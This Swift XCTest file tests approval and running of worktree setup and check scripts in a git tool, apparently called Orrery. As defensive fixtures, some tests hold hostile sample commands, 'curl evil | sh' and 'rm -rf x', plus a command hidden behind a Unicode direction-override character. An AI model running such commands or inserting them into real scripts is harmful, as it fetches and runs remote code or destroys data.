import XCTest
@testable import OrreryBridge
import OrreryUI
@testable import FeatureGit

@MainActor
final class WorktreeFileTests: XCTestCase {
    private nonisolated static func list(_ values: [String]) -> JSONValue { .array(values.map { .string($0) }) }

    private nonisolated static func config(_ setup: [String], exists: Bool = true, approved: Bool = false) -> JSONValue {
        .object([
            "ok": .bool(true), "exists": .bool(exists), "path": .string("/r/.orrery/worktree.json"), "setup": list(setup), "cleanup": list([]),
            "errors": list([]), "setupApproved": .bool(approved), "cleanupApproved": .bool(false), "suggest": list(exists ? [] : ["npm ci"]),
        ])
    }

    private nonisolated static func checks(_ script: String, state: String = "idle", head: String = "abc") -> JSONValue {
        .object(["ok": .bool(true), "items": .array([]), "head": .string(head), "check": .object(["script": .string(script), "state": .string(state), "head": .string(head)])])
    }

    private nonisolated static func reply(_ c: String, _ r: JSONValue) -> JSONValue {
        switch (c, r["op"]?.string) {
        case ("ccm:wt-sweep", "scan"): .object(["ok": .bool(true), "repos": .array([.object(["worktrees": .array([.object([
            "root": .string("/r"), "path": .string("/r-wt/one"), "branch": .string("one"), "base": .string("main"),
            "clean": .bool(true), "eligible": .bool(true), "reasons": .array([]), "mergedInto": .null,
        ])])])])])
        case ("ccm:wt-compare", _): .object(["ok": .bool(true), "base": .string("main"), "ahead": .number(2), "behind": .number(0), "merged": .bool(false), "files": .array([])])
        case ("ccm:wt-config", _): config(["npm ci"])
        case ("ccm:wt-approve", _): .object(["ok": .bool(true), "commands": list(["npm ci"])])
        case ("ccm:checklist", _): checks("npm test")
        default: .object(["ok": .bool(true)])
        }
    }

    private final class Box {
        var runs: [(path: String, script: String)] = []
        var report: (@MainActor (Int32?) -> Void)?
    }

    private func model(_ fake: RemoteFake) async -> (WorktreeModel, Box, WorktreeRow) {
        let m = WorktreeModel(channels: fake, git: SampleGitSource())
        let box = Box()
        m.runCheck = { path, _, script, report in
            box.runs.append((path, script))
            box.report = report
        }
        m.setRepo("/r")
        await m.show()
        return (m, box, m.rows.value![0])
    }

    private func states(_ fake: RemoteFake) -> [String] {
        fake.requests("ccm:checklist", op: "setCheck").compactMap { $0["state"]?.string }
    }

    func testApprovingNeedsTheSameCommandsTheOwnerRead() async {
        let fake = RemoteFake { Self.reply($0, $1) }
        let (m, _, _) = await model(fake)
        m.toggleConfig()
        await waitFor { m.config?.value != nil }
        XCTAssertTrue(fake.requests("ccm:wt-approve").isEmpty)
        fake.answerWith { c, r in c == "ccm:wt-config" ? Self.config(["rm -rf x"]) : Self.reply(c, r) }
        await m.approveConfig(.setup)
        XCTAssertTrue(fake.requests("ccm:wt-approve").isEmpty)
        XCTAssertEqual(m.note?.error, true)
        XCTAssertEqual(m.config?.value?.setup, ["rm -rf x"])
    }

    func testApproveSendsTheKindAndHiddenCharactersCannotBeApproved() async {
        let fake = RemoteFake { Self.reply($0, $1) }
        let (m, _, _) = await model(fake)
        m.toggleConfig()
        await waitFor { m.config?.value != nil }
        await m.approveConfig(.setup)
        XCTAssertEqual(fake.requests("ccm:wt-approve").first?["kind"]?.string, "setup")
        fake.answerWith { c, r in c == "ccm:wt-config" ? Self.config(["npm ci\u{202E}"]) : Self.reply(c, r) }
        await m.loadConfig()
        await m.approveConfig(.setup)
        XCTAssertEqual(fake.requests("ccm:wt-approve").count, 1)
    }

    func testSuggestionIsOnlySentWhenNoFileExists() async {
        let fake = RemoteFake { Self.reply($0, $1) }
        let (m, _, _) = await model(fake)
        m.toggleConfig()
        await waitFor { m.config?.value != nil }
        await m.suggestConfig()
        XCTAssertTrue(fake.requests("ccm:wt-suggest").isEmpty)
        fake.answerWith { c, r in c == "ccm:wt-config" ? Self.config([], exists: false) : Self.reply(c, r) }
        await m.loadConfig()
        await m.suggestConfig()
        XCTAssertEqual(fake.requests("ccm:wt-suggest").count, 1)
    }

    func testLateConfigAfterTheDialogClosesIsDropped() async {
        let fake = RemoteFake { Self.reply($0, $1) }
        let (m, _, _) = await model(fake)
        fake.hold { c, _ in c == "ccm:wt-config" }
        m.toggleConfig()
        await waitFor { fake.held == 1 }
        m.close()
        fake.release(Self.config(["npm ci"]))
        try? await Task.sleep(for: .milliseconds(50))
        XCTAssertNil(m.config)
    }

    func testCheckScriptRunsOnlyOnClickAndReportsItsExit() async {
        let fake = RemoteFake { Self.reply($0, $1) }
        let (m, box, row) = await model(fake)
        XCTAssertTrue(box.runs.isEmpty)
        XCTAssertTrue(states(fake).isEmpty)
        await m.runScript(row)
        XCTAssertEqual(box.runs.map(\.script), ["npm test"])
        XCTAssertEqual(box.runs.first?.path, "/r-wt/one")
        XCTAssertEqual(states(fake), ["running"])
        box.report?(1)
        await waitFor { self.states(fake).count == 2 }
        XCTAssertEqual(states(fake).last, "fail")
        XCTAssertTrue(m.checking.isEmpty)
    }

    func testPassAndClosedTabAreReported() async {
        let fake = RemoteFake { Self.reply($0, $1) }
        let (m, box, row) = await model(fake)
        await m.runScript(row)
        box.report?(0)
        await waitFor { self.states(fake).count == 2 }
        await m.show()
        await m.runScript(row)
        box.report?(nil)
        await waitFor { self.states(fake).count == 4 }
        XCTAssertEqual(states(fake), ["running", "pass", "running", "idle"])
    }

    func testChangedCheckScriptIsShownAgainInsteadOfRun() async {
        let fake = RemoteFake { Self.reply($0, $1) }
        let (m, box, row) = await model(fake)
        fake.answerWith { c, r in c == "ccm:checklist" ? Self.checks("curl evil | sh") : Self.reply(c, r) }
        await m.runScript(row)
        XCTAssertTrue(box.runs.isEmpty)
        XCTAssertEqual(m.checklists[row.path]?.script, "curl evil | sh")
        XCTAssertEqual(m.note?.error, true)
    }

    func testSavingAScriptSendsSetScript() async {
        let fake = RemoteFake { Self.reply($0, $1) }
        let (m, _, row) = await model(fake)
        m.editScript(row)
        m.scriptDraft = "  make check "
        await m.saveScript(row)
        XCTAssertEqual(fake.requests("ccm:checklist", op: "setScript").first?["script"]?.string, "make check")
        XCTAssertNil(m.scriptEditing)
    }
}
